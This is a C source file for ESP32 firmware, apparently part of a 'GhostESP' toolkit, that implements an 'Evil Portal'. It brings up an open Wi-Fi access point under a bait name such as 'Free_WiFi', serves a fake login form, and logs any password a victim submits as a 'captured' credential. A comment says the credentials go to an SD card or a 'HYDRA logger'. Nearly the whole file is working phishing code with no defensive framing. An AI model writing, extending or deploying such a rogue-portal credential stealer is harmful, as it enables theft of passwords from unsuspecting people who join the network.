#include "ghostesp_module.h"
#include "esp_wifi.h"
#include "esp_http_server.h"
#include "esp_log.h"
#include <string.h>

#define TAG "GHOSTESP_PORTAL"

static httpd_handle_t portal_server = NULL;
static char portal_ssid[32] = "Free_WiFi";
static char *portal_html = NULL;

static esp_err_t portal_handler(httpd_req_t *req) {
    if (portal_html) {
        httpd_resp_set_type(req, "text/html");
        httpd_resp_send(req, portal_html, strlen(portal_html));
    } else {
        httpd_resp_send(req, "<h1>Login</h1><form><input name=pass><button>Submit</button></form>", -1);
    }
    return ESP_OK;
}

static esp_err_t portal_submit_handler(httpd_req_t *req) {
    char buf[256];
    int ret = httpd_req_recv(req, buf, sizeof(buf) - 1);
    if (ret > 0) {
        buf[ret] = '\0';
        ESP_LOGI(TAG, "Credential captured: %s", buf);
        // Store to SD card or send to HYDRA logger
    }

    httpd_resp_send(req, "<h1>Connecting...</h1>", -1);
    return ESP_OK;
}

bool ghostesp_start_evilportal(const char *portal_name, const char *index_html) {
    ESP_LOGI(TAG, "Starting Evil Portal: %s", portal_name);

    strncpy(portal_ssid, portal_name, 31);
    if (index_html) {
        portal_html = strdup(index_html);
    }

    // Configure AP
    wifi_config_t ap_config = {
        .ap = {
            .ssid_len = strlen(portal_ssid),
            .channel = 1,
            .max_connection = 4,
            .authmode = WIFI_AUTH_OPEN,
        },
    };
    strncpy((char *)ap_config.ap.ssid, portal_ssid, 32);

    esp_wifi_set_mode(WIFI_MODE_AP);
    esp_wifi_set_config(WIFI_IF_AP, &ap_config);

    // Start captive portal DNS and HTTP server
    httpd_config_t config = HTTPD_DEFAULT_CONFIG();
    config.server_port = 80;

    if (httpd_start(&portal_server, &config) == ESP_OK) {
        httpd_uri_t uri_get = {
            .uri = "/",
            .method = HTTP_GET,
            .handler = portal_handler,
        };
        httpd_register_uri_handler(portal_server, &uri_get);

        httpd_uri_t uri_post = {
            .uri = "/submit",
            .method = HTTP_POST,
            .handler = portal_submit_handler,
        };
        httpd_register_uri_handler(portal_server, &uri_post);
    }

    ESP_LOGI(TAG, "Evil Portal active on '%s'", portal_ssid);
    return true;
}
